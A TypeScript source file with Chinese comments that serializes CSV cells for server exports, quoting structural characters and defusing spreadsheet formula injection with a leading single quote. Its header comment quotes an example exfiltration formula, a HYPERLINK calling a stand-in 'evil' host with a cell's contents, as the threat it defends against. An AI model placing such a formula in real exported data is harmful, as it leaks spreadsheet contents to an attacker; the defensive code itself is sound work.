// SPDX-License-Identifier: AGPL-3.0-only
// SPDX-FileCopyrightText: 2026 Anhui Reallysec Information Technology Ltd.
/**
 * CSV 单元格序列化 —— server/ 下所有 CSV 导出的唯一出口。
 *
 * 两件事：
 * 1. 结构转义：含逗号/引号/换行的值用引号包裹并把内部引号翻倍，否则一个带逗号的
 *    分类名就把列错开。
 * 2. 公式注入防护（CSV injection）：以 = + - @ 制表符 回车 开头的文本会被 Excel /
 *    WPS 当公式执行。why 必须处理：工单标题、分类大多来自告警，而告警内容由外部
 *    （攻击者也算）控制，一条标题为 `=HYPERLINK("http://evil/?"&A1,"点我")` 的告警，
 *    经分析师导出再打开就成了外带数据的入口。做法是前缀单引号 ' 让表格软件按文本处理
 *    （OWASP 推荐写法）。
 *
 * why 只处理字符串、不处理 number：数值由服务端聚合产生，不可能是公式；给 -5 这类
 * 负数加单引号反而会让它在表格里变成文本、没法再求和。
 */

const FORMULA_LEAD = /^[=+\-@\t\r]/

export function csvCell(v: unknown): string {
  if (v == null) return ''
  if (typeof v === 'number' || typeof v === 'bigint' || typeof v === 'boolean') return String(v)
  let s = String(v)
  if (FORMULA_LEAD.test(s)) s = `'${s}`
  return /[",\n\r]/.test(s) ? `"${s.replace(/"/g, '""')}"` : s
}

/** 一行 CSV（不含行尾换行） */
export function csvRow(values: readonly unknown[]): string {
  return values.map(csvCell).join(',')
}
